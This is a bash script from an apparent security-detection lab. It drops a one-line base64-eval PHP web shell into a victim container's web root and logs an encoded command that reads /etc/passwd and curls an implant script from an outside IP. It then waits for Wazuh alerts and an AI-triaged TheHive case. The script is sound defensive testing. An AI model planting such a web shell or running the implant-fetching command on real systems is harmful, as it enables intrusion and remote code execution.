#!/usr/bin/env bash
# Scenario 3: an obfuscated web shell is dropped and used to run a hidden command.
# ATT&CK: T1505.003 Web Shell, T1059.004 Unix Shell, T1027 Obfuscated Files or Information.
# Detection: Wazuh FIM (rule 100104) + log rule (100106). The 100106 alert is
# forwarded to Tracecat, which decodes the command and has a local AI assess it.
set -euo pipefail

WEBROOT=/var/www/html
SHELL_FILE=$WEBROOT/upload.php
export EVDIR=evidence/scenario-3
mkdir -p "$EVDIR"

# The hidden command the attacker runs through the web shell (base64-encoded on the wire)
HIDDEN='id; cat /etc/passwd | head -n 3; curl -s http://198.51.100.9/implant.sh'
CMD_B64=$(printf '%s' "$HIDDEN" | base64 -w0)

say "Scenario 3 - Obfuscated web shell command"
echo "Target: victim-web01   Web shell: $SHELL_FILE"

say "Step 1 - Drop an obfuscated PHP web shell in the web root (T1505.003)"
# Start from a clean state so the drop registers as a NEW file (realtime FIM rule
# 554 -> custom rule 100104). If a shell lingers from a previous run, remove it
# first and let realtime FIM record the deletion before we recreate it.
compose exec -T victim rm -f "$SHELL_FILE" 2>/dev/null || true
sleep 5
# A minimal, clearly-malicious-looking web shell. It is never executed (no PHP runtime
# in the lab); it exists so FIM detects it and so the file can be quarantined.
compose exec -T victim sh -c "cat > $SHELL_FILE <<'PHP'
<?php eval(base64_decode(\$_GET['cmd'])); ?>
PHP
echo dropped $SHELL_FILE"

say "Step 2 - Wait for Wazuh FIM rule 100104 (web shell dropped)"
wait_alert 100104 120 || die "Rule 100104 did not fire."

say "Step 3 - The web shell is invoked with a base64-obfuscated command (T1059.004, T1027)"
# The client port changes, as in real traffic, so each request is a distinct log line
compose exec -T victim logger -t webshell "\"GET /upload.php?cmd=$CMD_B64 HTTP/1.1\" 200 from 198.51.100.66 port $((RANDOM % 20000 + 40000))"
echo "logged obfuscated request (cmd is base64)"

say "Step 4 - Wait for Wazuh rule 100106 (obfuscated command)"
if ! wait_alert 100106 120; then
  echo "-- victim: log processes"
  compose exec -T victim sh -c "ps ax | grep -E 'rsyslogd|logcollector' | grep -v grep" || true
  echo "-- victim: last lines of /var/log/syslog"
  compose exec -T victim tail -n 5 /var/log/syslog || true
  echo "-- victim: agent log collector"
  compose exec -T victim sh -c "grep logcollector /var/ossec/logs/ossec.log | tail -n 8" || true
  die "Rule 100106 did not fire. The lines above show where the log stopped."
fi

say "Step 5 - Wait for the AI triage and its TheHive case (the local model can take minutes)"
rm -f "$EVDIR/ai-case.json"
found=""; start=$SECONDS
while [ $((SECONDS - start)) -lt 600 ]; do
  found=$(new_case wf3 || true)
  [ -z "$found" ] || break
  sleep 10
done
[ -n "$found" ] || die "No case was created. See the Runs tab in Tracecat, and: ./lab.sh compose logs --tail 60 tc-api"
jq . <<<"$found" > "$EVDIR/ai-case.json"
jq -r '"Case #\(.number): \(.title)\n\n\(.description)"' <<<"$found"

echo ""
echo "Now, as the analyst:"
echo "  1. Review this case: http://localhost:9000/thehive/cases/$(jq -r ._id <<<"$found")/details"
echo "  2. Tasks tab: complete the approval task to quarantine the file, or cancel it to reject"
echo "  3. Then check the response:  ./lab.sh scenario 3 --verify"
